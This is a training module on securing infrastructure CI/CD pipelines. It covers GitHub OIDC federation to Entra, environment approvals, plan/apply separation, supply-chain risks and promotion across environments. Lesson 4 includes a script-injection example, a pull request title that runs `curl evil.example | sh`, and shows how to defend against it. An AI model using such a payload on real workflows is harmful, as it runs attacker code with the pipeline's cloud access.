# Module 56: Secure CI/CD Pipelines for Infrastructure

A pipeline that deploys infrastructure holds the keys to your cloud. If an attacker or a careless change controls the pipeline, they control everything it can deploy. This module covers how to sign in without stored secrets, put approvals in front of production, split planning from applying, defend against supply-chain attacks, and promote changes through environments.

## Lesson 1: Federated credentials from GitHub Actions to Entra

A pipeline that deploys to Azure has to prove who it is, the same way you prove who you are when you sign in. This lesson explains the older way of doing that, why it is a liability, and the newer way that removes the stored password altogether. By the end you should be able to set up a GitHub Actions workflow that signs in to Azure with no secret, and explain which setting decides which workflows are allowed in.

### The problem with a stored secret

Picture a company called Contoso with a GitHub repository named `infra` that holds its infrastructure code. A workflow in that repository needs to create and change Azure resources. Azure only accepts requests from an identity it knows, so someone creates an **app registration** in Microsoft Entra ID, the identity service behind Azure sign-in. The app registration works as a **service principal**, which is an account for software rather than for a person. Then a **client secret**, effectively a long generated password, is created for it and pasted into the repository's secret store so the workflow can use it.

That works, and for years it was the standard. But the secret is a risk with several faces. It is valid for months, so anyone who copies it from a log, a laptop or a former colleague's notes can sign in as the pipeline from anywhere. It expires, so one day deployments fail until someone makes a new one and remembers every place it was pasted. And nobody can tell, looking at a sign-in with that secret, whether it came from the real workflow or from a thief. The question to solve is how to let the workflow prove its identity without anyone holding a long-lived password.

### How workload identity federation works

The answer is **workload identity federation**. Instead of Entra checking a password, it agrees in advance to trust tokens issued by another system, here GitHub. GitHub is able to vouch for a workflow run because GitHub itself knows exactly which repository, branch and environment that run belongs to.

The exchange has four steps. First, a job in your workflow asks GitHub for an **OIDC token**. OIDC stands for OpenID Connect, a standard for signed identity statements, and the token is a small signed document, valid for a short time, that says "this is a job from repository `contoso/infra`, running for the `prod` environment". GitHub only hands one out if the job has the permission `id-token: write`. Second, the job sends that token to Entra. Third, Entra checks the signature using GitHub's public keys and compares the claims inside the token with a **federated credential** you configured on the app registration. Fourth, if they match, Entra returns an ordinary Azure access token that lasts for a short time. No password existed at any point, so there is nothing to leak, rotate or expire.

The federated credential has three fields that matter. The **issuer** is the system that signs the token, which for GitHub Actions is `https://token.actions.githubusercontent.com`. The **audience** says who the token is meant for, and Microsoft recommends `api://AzureADTokenExchange`. The **subject** says which workload is allowed in, and it is the field that carries your security decision.

### The subject decides who gets in

GitHub builds the subject from facts about the run, and Entra compares it with your credential character for character. Microsoft's documentation gives the formats. A job tied to a GitHub environment has the subject `repo:contoso/infra:environment:prod`. A job not tied to an environment carries the branch or tag, such as `repo:contoso/infra:ref:refs/heads/main`. A job triggered by a pull request carries `repo:contoso/infra:pull_request`.

Two rules follow from this. Wildcards are not supported in any federated credential field, so you cannot say "any branch": you create one credential for each subject you want to allow, and an app can hold at most 20 of them. And a wrong subject is not detected when you save it. Entra creates the credential happily, and the mistake only shows when a workflow tries to sign in and the exchange fails. If you see an error saying no matching federated identity record was found, compare the subject GitHub sent with the one in Entra, because a stray capital letter or a misspelled environment name is the usual cause.

Because the subject can name an environment, you can tie production access to the approval rules of that environment, which the next lesson builds on.

### Giving the identity only the access it needs

Signing in proves who the pipeline is, but what it may do is decided separately by **Azure role-based access control** (RBAC), which you met earlier in the path. A common beginner shortcut is to give the pipeline's identity Contributor on the whole subscription. If the pipeline is ever tricked, the damage then covers everything. Give it a role at the smallest scope that works, for example Contributor on the resource group `rg-app-prod` only.

It also helps to use two identities. One is read-only and signs in for pull requests so that previews can run. The other can write and signs in only for the production environment. Even a fully hijacked pull request job then cannot change anything.

AWS follows the same idea. You register GitHub as an **IAM OIDC identity provider**, then create an IAM role whose trust policy allows `sts:AssumeRoleWithWebIdentity` only when the token's claims name your repository, and the workflow assumes that role for temporary credentials.

### In practice

The values below are examples. First save the credential definition as `credential.json`, naming the production environment as the only subject:

```json
{
  "name": "github-prod",
  "issuer": "https://token.actions.githubusercontent.com",
  "subject": "repo:contoso/infra:environment:prod",
  "audiences": ["api://AzureADTokenExchange"]
}
```

Create it on the app registration. `--id` takes the app's object ID, application (client) ID or identifier URI, and `--parameters` points at the file:

```bash
az ad app federated-credential create \
  --id <APP_OBJECT_ID> \
  --parameters credential.json
```

Then grant the app a role at a narrow scope. `--assignee` is the app's client ID and `--scope` limits the role to one resource group:

```bash
az role assignment create \
  --assignee <APP_CLIENT_ID> \
  --role Contributor \
  --scope /subscriptions/<SUBSCRIPTION_ID>/resourceGroups/rg-app-prod
```

In the workflow, `id-token: write` lets the job request the OIDC token, and the `azure/login` action does the exchange. The client, tenant and subscription IDs are identifiers, not passwords. GitHub's own Azure guide stores them as repository secrets, which is fine; this example uses variables because nothing in them can sign in by itself:

```yaml
permissions:
  id-token: write
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: prod
    steps:
      - uses: actions/checkout@v4
      - uses: azure/login@v2
        with:
          client-id: ${{ vars.AZURE_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
```

If the login step fails, check three things in order: that `id-token: write` is present, that the subject in Entra equals the one the job sent, and that the audience is `api://AzureADTokenExchange`.

### Common mistakes

- Keeping a client secret "just in case" after moving to federation, which leaves the very risk you removed.
- Creating one federated credential for a branch subject and then letting that same identity write to production, instead of using an environment subject for production.
- Granting Owner or Contributor at subscription scope because it is quicker.
- Forgetting `id-token: write`, so GitHub never issues the token.
- Assuming a saved credential is correct. Entra does not check the subject until a sign-in is attempted.

### Key ideas

- Federation replaces a stored password with a short-lived token that GitHub signs and Entra verifies.
- The issuer, audience and subject in the federated credential decide who is trusted, and the subject is the real access control.
- Subjects must match exactly, wildcards are not supported, and errors appear only at sign-in.
- RBAC still decides what the identity may do, so assign roles at the smallest scope and use separate read and write identities.
- The client, tenant and subscription IDs are identifiers, not secrets.

### Key terms

- **Workload identity federation**: trusting another system's tokens in place of stored secrets.
- **OIDC token**: a signed, short-lived proof of identity issued to a workflow run.
- **Federated credential**: the Entra setting that says which issuer, audience and subject to trust.
- **Subject claim**: the part of the token that says which repository, branch or environment is signing in.
- **Audience**: who the token is meant for.
- **Service principal**: an account for software rather than a person.

## Lesson 2: Environments, approvals and protected branches

Good sign-in controls are wasted if anyone can push code straight to production, because the pipeline will faithfully deploy whatever it is given. This lesson shows how to put people between a change and the cloud using three GitHub features: protected branches, code owners and environments. You will be able to describe how they work together and set up a production deployment that waits for a second person.

### Protecting the branch where changes land

In a normal workflow, nobody edits `main` directly. A person creates a branch, makes their change and opens a **pull request**, which is a request to merge the branch into `main` that other people can read and comment on. Nothing technical forces this habit until you turn it on. **Branch protection** (GitHub also offers rulesets, which do the same job with more options) lets you enforce rules on `main`: changes must arrive by pull request, a set number of other people must approve, named checks such as validation must pass, and nobody may force-push over history or delete the branch.

Say Contoso's `infra` repository deploys to production whenever `main` changes. Without protection, one engineer with a stolen laptop session could push a change that opens a firewall and have it live in minutes. With protection, the same change needs a pull request, a reviewer who is not the author, and passing checks. The pipeline did not get smarter, but a second human now stands in the way.

Two settings are easy to forget. Dismissing stale approvals means that if the author pushes new commits after being approved, the approval is withdrawn and must be given again, so nobody can get a harmless change approved and then swap in a different one. Applying the rules to administrators means there is no quiet bypass for the people with the most power.

### Choosing who reviews what

Not every reviewer is qualified to judge every file. A **CODEOWNERS** file in the repository maps paths to people or teams. If it says the network team owns `network/` and the platform team owns `.github/workflows/`, then a pull request touching those folders needs a review from that team, provided branch protection has "require review from code owners" switched on. The workflow folder deserves special attention, because whoever can edit a workflow can change what the pipeline does and what it can reach.

### Environments as gates in front of production

A branch rule protects the code. An **environment** protects the act of deploying. (GitHub Free accounts can use environments only in public repositories; private repositories need a paid plan such as Team or Pro.) In GitHub, an environment such as `prod` is a named deployment target. You can attach **required reviewers**, a wait timer, and a limit on which branches may deploy to it. A job that declares `environment: prod` pauses before it starts and shows a banner asking the reviewers to approve or reject. Until someone approves, the job has no access to the environment's secrets and variables, which are stored per environment, so the production client ID is simply not visible to a job that has not passed the gate.

This connects to the previous lesson. When a job uses an environment, GitHub puts the environment name in the OIDC subject, giving `repo:contoso/infra:environment:prod`. If your Entra federated credential for production accepts only that subject, then Azure itself refuses a production sign-in from any job that did not go through the approval gate. Even someone who edits a workflow to skip the approval cannot obtain a production token without it. The two controls lock each other in place.

### Separation of duties

Behind all of this is an old idea called **separation of duties**: no single person should be able to write, approve and release a sensitive change alone. GitHub's environment settings include an option to prevent the person who triggered the deployment from approving it. Turn it on for production. Azure DevOps has equivalents, with branch policies and environments that hold approvals and checks.

Approvals also have a cost, which is attention. If reviewers are flooded with requests and every pull request is urgent, they begin to click approve without reading. Good teams keep changes small, put the plan output (covered in the next lesson) in front of the reviewer, and keep the approval list short and specific. Be aware that some of these features, such as required reviewers on environments in private repositories, depend on your GitHub plan, so check what yours includes before designing around them.

### In practice

A job that pauses for approval needs one line:

```yaml
jobs:
  apply-prod:
    runs-on: ubuntu-latest
    environment: prod    # pauses here until a reviewer approves
    steps:
      - run: echo "Approved. Applying to production."
```

A sensible rule set for `main` in the `infra` repository:

- Require a pull request with at least one approval from someone other than the author.
- Require the validate and plan checks to pass.
- Dismiss stale approvals when new commits are pushed.
- Block force pushes and deletion.
- Include administrators, so the rules have no bypass.

For the `prod` environment, require two reviewers from the platform team, prevent self-review, and allow deployments only from `main`. After a deployment, open the repository's audit log or the deployment history to see who approved which run. A good check is to open a test pull request as a non-admin and confirm that you really cannot merge without a review.

### Common mistakes

- Protecting `main` but letting administrators bypass every rule.
- Creating an environment with no required reviewers, so it is only a label.
- Letting the same single person write, approve and deploy.
- Trusting the whole repository with the production identity instead of only the `prod` environment.
- Leaving `.github/workflows/` outside code owner review, so someone can change the pipeline without a second pair of eyes.

### Key ideas

- Branch protection forces changes through pull requests with reviews and passing checks.
- CODEOWNERS sends each part of the repository to the people qualified to judge it.
- An environment pauses a job until named reviewers approve, and holds its own secrets and variables.
- Putting the environment in the OIDC subject makes Azure enforce the approval gate.
- Separation of duties means the author of a change is not its only approver.

### Key terms

- **Branch protection**: rules that control how changes reach a branch.
- **CODEOWNERS**: a file naming the reviewers required for parts of a repository.
- **Environment**: a named deployment target with its own rules and secrets.
- **Required reviewer**: a person who must approve before a job runs.
- **Separation of duties**: splitting a sensitive process so no one person can do it all.
- **Pull request**: a proposed change that others review before it is merged.

## Lesson 3: Plan on pull request and apply on merge

Infrastructure changes are risky because a small edit in a file can destroy a database. The safest common pattern lets everyone see what will change before it happens, then applies exactly what was reviewed. This lesson explains that pattern, why it uses two identities, and what can go wrong when the plan and the apply drift apart.

### Preview first, change second

Tools such as Terraform and Bicep are **declarative**: you describe the end state you want, and the tool works out what must change to get there. Both can show that work in advance. Terraform calls the preview a **plan**: a list of resources it will add, change or destroy. Bicep and ARM deployments offer the same through `what-if`. A preview costs nothing and changes nothing, which is why it is the right thing to show a reviewer.

Take Contoso's pull request that changes a virtual machine size in `infra/`. Reading the code diff, a reviewer sees one changed line. Reading the plan, the reviewer might learn that the change forces the VM to be replaced, which means downtime. Reviewing code alone hides this kind of consequence, so the pipeline should run the plan whenever a pull request opens and show it where reviewers already look, for example as a comment or a job summary.

The preview also guards against drift. If someone changed a resource by hand in the portal, the plan lists that difference too, because the tool compares the code, the recorded state and what really exists. A reviewer who sees an unexpected line in the plan can ask why before anything is touched. This is why the plan belongs in the review conversation and not only in a log that nobody opens, and why a pull request that cannot produce a plan should not be merged.

### Two jobs, two identities

The pattern splits the pipeline in two. On a **pull request**, a plan job runs checks and the preview. On a **merge to main**, an apply job makes the change, normally after the environment approval from lesson 2. These jobs should sign in as different identities. The plan identity is read-only: Reader on the subscription, plus read access to wherever the Terraform state is stored. Only the apply identity can write.

This matters because pull request code is not yet trusted. Whoever opens the pull request can change the workflow file in their branch, so the job runs whatever they wrote. If that job could sign in with a write-capable identity, review would come too late to help. With a read-only identity, the worst a malicious pull request can do is read. In the previous lessons you saw how to enforce this: the plan identity trusts the `pull_request` subject, and the apply identity trusts only `environment:prod`.

Pull requests from forks, copies of your repository made by outsiders, are treated more strictly by GitHub: with the exception of the `GITHUB_TOKEN`, repository secrets are not passed to a workflow triggered from a fork, and that token is restricted too. Be careful with the `pull_request_target` trigger, which runs with higher privileges. GitHub's guidance is never to check out and run untrusted pull request code in a workflow that uses it.

### Applying the plan that was reviewed

There is a subtle gap in the simple version. The plan was produced when the pull request opened. The apply runs later, after review, and plans again at that moment. In between, the world may have changed: someone edited a resource in the portal, or another merge landed. The second plan can then differ from the one the reviewer read, and nobody approved the difference.

The stricter design closes the gap. The plan job saves its result to a file with `terraform plan -out=tfplan` and uploads it as a workflow artifact. After approval, the apply job downloads the file and runs `terraform apply tfplan`. Applying a saved plan runs exactly the reviewed actions and does not ask for confirmation, since the plan is the confirmation. If the state has changed since the plan was made, Terraform refuses with a message that the saved plan is stale, and you plan again. Treat the saved file as sensitive, because it can contain secret values.

Finally, protect against two applies at once. A **concurrency group** in GitHub Actions makes a second run wait for the first, with `cancel-in-progress: false` so a running apply is never cancelled halfway. Terraform also locks its state while it works, which is the last line of defence, but you should not rely on it alone.

### In practice

This simplified workflow runs the plan on pull requests and an apply on pushes to `main`. `concurrency` serialises the runs, and `paths` limits triggers to infrastructure changes:

```yaml
name: infra
on:
  pull_request:
    paths: ['infra/**']
  push:
    branches: [main]
    paths: ['infra/**']

permissions:
  id-token: write
  contents: read
  pull-requests: write

concurrency:
  group: infra-prod
  cancel-in-progress: false

jobs:
  plan:
    if: github.event_name == 'pull_request'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: azure/login@v2
        with:
          client-id: ${{ vars.PLAN_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
      - run: terraform -chdir=infra init
      - run: terraform -chdir=infra plan -out=tfplan -no-color

  apply:
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    environment: prod
    steps:
      - uses: actions/checkout@v4
      - uses: azure/login@v2
        with:
          client-id: ${{ vars.APPLY_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
      - run: terraform -chdir=infra init
      - run: terraform -chdir=infra apply -auto-approve
```

The apply job here plans again on merge, which is the simple version. To make it strict, save `tfplan` as an artifact in the plan job and have the apply job run `terraform -chdir=infra apply tfplan` instead. When reading a plan, look first at the summary line, such as `Plan: 1 to add, 0 to change, 1 to destroy`, and then for any resource marked as replaced. A destroy you did not expect is the signal to stop the merge.

### Common mistakes

- Using one powerful identity for both pull requests and apply.
- Applying on every push to every branch instead of only `main`.
- Reviewing the code but never the plan.
- Letting two pipelines apply the same state at once.
- Printing plan output that includes secret values into a public log.
- Using `pull_request_target` to run code from a fork with access to secrets.

### Key ideas

- A plan or what-if preview shows consequences that a code diff hides.
- Plan on pull request with a read-only identity, apply on merge with a write identity behind an approval.
- A saved plan applies exactly what was reviewed, and Terraform rejects it if the state has moved on.
- Concurrency groups and state locking stop two applies from colliding.
- Fork pull requests get no secrets by default, so do not undo that protection.

### Key terms

- **Plan on pull request**: running a preview so reviewers see the change before merge.
- **Apply on merge**: deploying only after the change is approved and merged.
- **Saved plan**: a plan file that is applied exactly as reviewed.
- **Concurrency group**: a setting that makes runs wait for each other.
- **Least privilege**: giving an identity only the access it needs.
- **Declarative**: describing the end state you want rather than the steps to reach it.

## Lesson 4: Pipeline supply-chain risks

A pipeline is mostly other people's code: actions written by strangers, scripts copied from guides, Terraform providers and modules. Each one runs with your pipeline's access, so each one is a possible way in. This lesson shows the main attacks against pipelines and the habits that blunt them, so you can review a workflow with a suspicious eye.

### Why dependencies are an attack path

A **supply-chain attack** compromises something you depend on instead of attacking you directly. If the attacker's code runs inside your pipeline, it has everything the pipeline has: the OIDC token that signs in to Azure, the repository contents and any secrets the job can read. Attackers like this route because compromising one popular component reaches thousands of pipelines at once.

The weak point is how dependencies are named. In a workflow, `uses: actions/checkout@v4` means "run whatever code the tag `v4` points to when the job starts". A tag or branch name is only a label, and its owner can move it to different code at any time. An attacker who takes over a maintainer's account can do the same. Real incidents have followed this pattern: in March 2025 a widely used third-party action was altered so that it printed secrets from workflow logs into the logs, and repositories that referenced it by a movable tag ran the altered code.

The defence is to **pin** third-party actions to a full-length **commit SHA**, the long hexadecimal identifier of one exact snapshot of the code, which cannot be moved. GitHub's hardening guide recommends this, and says to confirm the SHA comes from the action's own repository and not from a fork. Pinning has a cost, because you no longer pick up fixes automatically. Tools such as Dependabot offer the answer: they open pull requests that update the SHA to a newer release, which you review like any other change.

### Untrusted text inside commands

The second attack uses data instead of code. Many events carry text written by outsiders: a pull request title, a branch name, an issue comment. If a workflow pastes that text into a shell command using `${{ ... }}`, GitHub substitutes the text before the shell sees it. A pull request titled `"; curl evil.example | sh; echo "` then turns a harmless `echo` line into a command the author chose. This is **script injection**.

The fix is to hand the value to the shell as data. Assign it to an environment variable in the step's `env:` block and refer to `"$PR_TITLE"` in the script, so the shell treats it as one string and never as code to execute. GitHub's hardening guide recommends exactly this, along with quoting shell variables.

### Limiting what a compromised job can do

You cannot make every dependency perfect, so you also reduce the damage. Every job receives a `GITHUB_TOKEN` for talking to GitHub. Set its default permissions to read-only, then grant more only to the jobs that need them, by declaring `permissions:` at the top of each workflow. A hijacked job then has little to work with.

Runners matter too. A **self-hosted runner** is a machine you run to execute jobs. A normal runner is destroyed after each job, but a self-hosted one can keep files and processes from the last job, and it often sits inside your network. GitHub warns that self-hosted runners should almost never be used with public repositories, because anyone who can get a pull request run can run code on that machine. Where you need them, prefer **ephemeral** runners that exist for one job and then disappear.

### Terraform and Bicep have their own supply chains

Infrastructure code adds a second layer. Terraform downloads **providers**, which are plugins that talk to Azure or AWS, and **modules**, which are reusable bundles of configuration. Running `terraform init` records the exact provider versions and checksums in the **dependency lock file** `.terraform.lock.hcl`. Commit that file, so every run uses the same providers and a swapped-out download fails the checksum. Pin module versions too, and read the change log before upgrading.

Also treat the **state file** and pipeline logs as sensitive. State often contains resource attributes such as connection strings and passwords in plain text, and logs can be read by anyone with repository access. Store state in a protected backend, mask secrets, and never echo them. Finally, keep an inventory of the actions and modules your pipelines use, so that when a component is announced as compromised you can find every pipeline that used it in minutes, not days.

### In practice

Pin an action to a commit and note the human-readable version in a comment. The SHA below is a placeholder:

```yaml
- uses: actions/checkout@<FULL_COMMIT_SHA>  # v4.x.y
```

Compare an unsafe step with a safer one. In the first, the title becomes part of the script. In the second, the shell receives it as plain data:

```yaml
# Unsafe: the title becomes part of the shell script
- run: echo "${{ github.event.pull_request.title }}"

# Safer: the shell treats it as plain data
- run: echo "$PR_TITLE"
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
```

Start each workflow with minimal token permissions:

```yaml
permissions:
  contents: read
```

Record and commit provider versions. `-upgrade` lets `init` select newer versions allowed by your constraints and rewrite the lock file:

```bash
terraform init -upgrade
git add .terraform.lock.hcl
```

Finally, protect the workflow folder itself. With a CODEOWNERS rule for `.github/workflows/`, a change to a pipeline needs the platform team's review. When auditing a repository, search workflows for `${{ github.event.` inside `run:` lines, for `uses:` lines that end in a branch name or tag, and for `permissions: write-all`.

### Common mistakes

- Trusting an action because it is popular. Popularity makes it a more attractive target.
- Pinning once and never updating, so known bugs stay in your pipeline.
- Putting a pull request title, branch name or issue text straight into a script.
- Running untrusted pull requests on a persistent self-hosted runner.
- Deleting `.terraform.lock.hcl` from the repository because it causes merge conflicts.
- Leaving secrets in state files that many people can read.

### Key ideas

- Anything your pipeline runs inherits the pipeline's access, so dependencies are part of your attack surface.
- Tags and branches move. A full commit SHA does not.
- Untrusted text must reach scripts through environment variables, never through direct substitution.
- Read-only default token permissions and ephemeral runners limit the damage from a compromise.
- Commit the Terraform lock file, pin module versions, and protect state and logs.

### Key terms

- **Supply-chain attack**: an attack through software or services you depend on.
- **Commit SHA pinning**: referencing a dependency by an unchangeable commit hash.
- **Script injection**: untrusted text being run as commands.
- **Ephemeral runner**: a runner created fresh for one job and then destroyed.
- **Lock file**: a record of exact dependency versions and checksums.
- **Provider**: a Terraform plugin that manages one kind of platform, such as Azure.

## Lesson 5: Promoting changes across dev, test and prod

A change that has only run in an engineer's head has not been tested. In a mature pipeline a change earns its way to production by passing through environments, with the same code at every step and only the settings differing. This lesson explains how to organise that so that what you test is what you ship, and how to stay safe if a deployment still goes wrong.

### Build once, promote the same change

Imagine Contoso's web application needs a bigger database. An engineer changes the template and deploys it to a **dev** environment, where nothing important lives, and it works. The temptation is then to tweak the template slightly before sending it to production. But the tweak was never tested, and it is exactly where problems hide. The principle is to **build once and promote**: the template or module version that passed in dev is the very same one that reaches test and then prod. Promotion moves the change forward, and nobody edits it along the way.

Different environments obviously need different sizes and names. Dev may use one small VM, prod three large ones. The rule is that environments differ in **parameters**, never in code. Keep one template and give each environment its own parameter file that holds names, sizes and counts. With Terraform these are often `dev.tfvars` and `prod.tfvars`. With Bicep they are `.bicepparam` files, one per environment.

### Keeping environments apart

Separate environments are only useful if a mistake in one cannot reach another. Give each environment its own **subscription or resource group**, its own **state file** if you use Terraform, and its own **pipeline identity**. If dev and prod share one identity or one state file, a typo in a dev deployment can overwrite production, which defeats the purpose of having dev at all. The identities from lesson 1 fit here: the dev identity may only touch `rg-app-dev`, and the prod identity only `rg-app-prod`.

A common mistake in source control is to create one branch per environment. Over time those branches drift apart, merges between them become risky, and nobody knows what prod really runs. Use a single branch and a pipeline with several **deployment stages** instead. The usual order is dev, which deploys automatically after merge, then test, which runs automated checks and integration tests, then prod, which waits behind the approval gate from lesson 2. Use the same module versions in every stage, and promote a new module version through the stages the same way as any other change.

### Making production safer without making it different

It is tempting to treat production as a special place with its own rules. That is dangerous, because the first time production's configuration runs is then the production deployment itself. The better rule is to make prod **safer, not different**: the same template, plus extra protection around it. That means more approvers, a plan or what-if review before apply, stricter policy such as Azure Policy deny rules, and resource locks on the most critical resources. Keep dev close enough to prod that its results mean something. If dev has no network rules and prod does, a dev success proves little.

After each stage, run a **smoke test**: a quick check that the deployment works at the most basic level, such as requesting the application's health page and expecting a success response. If the smoke test fails, the pipeline stops and later stages never run. This is what keeps a broken change away from production.

### When a production deployment fails

Sometimes a change still fails in production, because production has real data, real traffic or a setting that tests never exercised. The usual **rollback** is to revert the change in Git, merge the revert and let the pipeline deploy the previous version through the same stages. This keeps Git as the record of what is running.

Be honest about the limits. Reverting code does not undo data changes. If a deployment deleted a database or ran a migration, reverting the template will not bring the data back. Resources that hold data need backups taken before risky changes, and the plan review is where you notice a destroy before it happens. Afterwards, write a short post-incident review that asks why dev and test did not catch the problem, and improve the tests or the parameters so that they will next time.

### In practice

One template and one parameter file per environment:

```text
infra/
  main.bicep
  parameters/
    dev.bicepparam
    test.bicepparam
    prod.bicepparam
```

The template stays the same. Only the parameter file changes. The `using` line ties the file to its template:

```bicep
// prod.bicepparam
using '../main.bicep'

param environment = 'prod'
param vmSize = 'Standard_D4s_v5'
param instanceCount = 3
```

Deploy the same template to each environment with its own parameters, shown here for dev. `az deployment group create` deploys into a resource group:

```bash
az deployment group create \
  --resource-group rg-app-dev \
  --template-file infra/main.bicep \
  --parameters infra/parameters/dev.bicepparam
```

In the pipeline, build three stages named dev, test and prod. Give prod a GitHub environment with required reviewers and its own federated identity. Add a smoke-test step after each deployment. When a production deployment fails, revert the commit with `git revert <commit>`, open the pull request, and let the same pipeline carry the revert forward.

### Common mistakes

- A prod configuration that has never run in a lower environment.
- Testing a change in dev, then editing it before it reaches prod.
- Using one identity or one state file across all environments.
- Skipping test because "it is a small change".
- Making dev so different from prod that its results mean nothing.
- Assuming a revert restores deleted data.

### Key ideas

- Build once and promote the same tested change through dev, test and prod.
- Environments differ in parameters, not in code, and each has its own scope, state and identity.
- Use one branch with several stages, not one branch per environment.
- Make prod safer with approvals and plan review, not different in design.
- Rollback is a revert in Git, but data changes need backups.

### Key terms

- **Promotion**: moving the same tested change to the next environment.
- **Parameter file**: settings that differ per environment.
- **Deployment stage**: one step in a pipeline that targets one environment.
- **Smoke test**: a quick check that the deployment basically works.
- **Rollback**: returning to a previous known-good version.
- **Post-incident review**: a written look back at why a failure happened and how to prevent it.
